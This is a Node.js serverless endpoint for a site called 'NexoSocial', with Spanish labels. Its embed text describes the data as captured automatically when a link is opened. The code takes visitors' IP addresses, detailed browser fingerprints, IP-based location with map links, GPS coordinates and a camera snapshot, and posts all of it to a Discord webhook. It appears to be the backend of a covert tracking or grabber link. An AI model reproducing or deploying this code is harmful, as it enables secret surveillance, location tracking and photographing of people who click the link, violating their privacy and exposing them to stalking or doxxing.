const fetch = require("node-fetch");

module.exports = async (req, res) => {
  // CORS
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  res.setHeader("Access-Control-Allow-Methods", "POST, OPTIONS");

  if (req.method === "OPTIONS") {
    return res.status(200).end();
  }

  if (req.method !== "POST") {
    return res.status(405).send("Method Not Allowed");
  }

  const WEBHOOK_URL = process.env.DISCORD_WEBHOOK_URL;
  if (!WEBHOOK_URL) {
    console.error("DISCORD_WEBHOOK_URL no configurado en Vercel.");
    return res.status(500).send("Server misconfigured");
  }

  try {
    const body = typeof req.body === "string" ? JSON.parse(req.body) : req.body;

    const clientIP =
      req.headers["x-forwarded-for"] ||
      req.headers["client-ip"] ||
      req.headers["x-real-ip"] ||
      "Desconocida";
    const userAgent = req.headers["user-agent"] || "Desconocido";

    // =========================================================
    // TIPO 1: FINGERPRINT
    // =========================================================
    if (body.type === "fingerprint") {
      const fields = [
        { name: "IP", value: clientIP, inline: true },
        { name: "User-Agent", value: userAgent.substring(0, 200), inline: false },
      ];

      if (body.fingerprint) {
        const fp = body.fingerprint;
        const fpLines = [];
        if (fp.screenWidth && fp.screenHeight) fpLines.push("**Pantalla:** " + fp.screenWidth + "x" + fp.screenHeight);
        if (fp.colorDepth) fpLines.push("**Profundidad Color:** " + fp.colorDepth + " bits");
        if (fp.languages) fpLines.push("**Idiomas:** " + fp.languages);
        if (fp.timezone) fpLines.push("**Zona Horaria:** " + fp.timezone);
        if (fp.platform) fpLines.push("**Plataforma:** " + fp.platform);
        if (fp.cores) fpLines.push("**Nucleos CPU:** " + fp.cores);
        if (fp.memory) fpLines.push("**RAM (aprox):** " + fp.memory + " GB");
        if (fp.touchPoints !== undefined) fpLines.push("**Touch Points:** " + fp.touchPoints);
        if (fp.connectionType) fpLines.push("**Conexion:** " + fp.connectionType);

        if (fpLines.length > 0) fields.push({ name: "Huella Digital del Navegador", value: fpLines.join("\n"), inline: false });
        if (fp.plugins) fields.push({ name: "Plugins", value: (fp.plugins || "Ninguno").substring(0, 500), inline: false });
        if (fp.fonts) fields.push({ name: "Fuentes Detectadas", value: (fp.fonts || "No detectadas").substring(0, 500), inline: false });
        if (fp.canvasHash) fields.push({ name: "Canvas Fingerprint", value: fp.canvasHash, inline: true });
        if (fp.gpuVendor || fp.gpuRenderer) fields.push({ name: "GPU", value: (fp.gpuVendor || "?") + " / " + (fp.gpuRenderer || "?"), inline: false });
        if (fp.doNotTrack) fields.push({ name: "Do Not Track", value: String(fp.doNotTrack), inline: true });
        if (fp.cookiesEnabled !== undefined) fields.push({ name: "Cookies", value: fp.cookiesEnabled ? "Habilitadas" : "Deshabilitadas", inline: true });
      }

      if (body.ipLocation) {
        const loc = body.ipLocation;
        var locationLines = [];
        if (loc.ciudad) locationLines.push("**Ciudad:** " + loc.ciudad);
        if (loc.region) locationLines.push("**Region:** " + loc.region);
        if (loc.pais) locationLines.push("**Pais:** " + loc.pais + " (" + (loc.codigo_pais || "") + ")");
        if (loc.codigo_postal) locationLines.push("**Codigo Postal:** " + loc.codigo_postal);
        if (loc.latitud && loc.longitud) locationLines.push("**Coordenadas:** [" + loc.latitud + ", " + loc.longitud + "](https://www.google.com/maps?q=" + loc.latitud + "," + loc.longitud + ")");

        if (locationLines.length > 0) fields.push({ name: "Ubicacion por IP", value: locationLines.join("\n"), inline: false });

        var ispLines = [];
        if (loc.isp) ispLines.push("**ISP:** " + loc.isp);
        if (loc.tipo_red) ispLines.push("**Red:** " + loc.tipo_red);
        if (loc.zona_horaria) ispLines.push("**Zona Horaria:** " + loc.zona_horaria);

        if (ispLines.length > 0) fields.push({ name: "Proveedor de Internet", value: ispLines.join("\n"), inline: false });
        if (loc.ip) fields[0].value = loc.ip;
      }

      if (body.earlyLat && body.earlyLon) {
        fields.push({
          name: "GPS Inicial (permiso #1)",
          value: "[" + body.earlyLat + ", " + body.earlyLon + "](https://www.google.com/maps?q=" + body.earlyLat + "," + body.earlyLon + ") (+-" + (body.earlyAcc || "?") + "m)",
          inline: false,
        });
      }

      const embed = {
        title: "Nuevo visitante en NexoSocial",
        description: "Datos capturados automaticamente al abrir el link.",
        color: 0x06b6d4,
        fields: fields,
        timestamp: new Date().toISOString(),
        footer: { text: "NexoSocial - Fingerprint" },
      };

      if (body.earlyCameraCapture) {
        const boundary = "----NexoBoundary" + Date.now();
        const payloadJson = JSON.stringify({ embeds: [embed] });

        var multipartText = "--" + boundary + "\r\n";
        multipartText += 'Content-Disposition: form-data; name="payload_json"\r\n';
        multipartText += "Content-Type: application/json\r\n\r\n";
        multipartText += payloadJson + "\r\n";

        var base64Cam = body.earlyCameraCapture.replace(/^data:image\/\w+;base64,/, "");
        var camBuf = Buffer.from(base64Cam, "base64");
        var camHeader = "--" + boundary + "\r\n" +
          'Content-Disposition: form-data; name="files[0]"; filename="camara_inicial.jpg"\r\n' +
          "Content-Type: image/jpeg\r\n\r\n";
        var closing = "\r\n--" + boundary + "--\r\n";

        var fullBuf = Buffer.concat([
          Buffer.from(multipartText, "utf-8"),
          Buffer.from(camHeader, "utf-8"),
          camBuf,
          Buffer.from(closing, "utf-8"),
        ]);

        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "multipart/form-data; boundary=" + boundary },
          body: fullBuf,
        });
      } else {
        await fetch(WEBHOOK_URL, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ embeds: [embed] }),
        });
      }

      return res.status(200).json({ success: true });
    }

    return res.status(400).send("Unknown type");

  } catch (error) {
    console.error("Error en la funcion collect:", error);
    return res.status(500).json({ error: "Error interno" });
  }
};
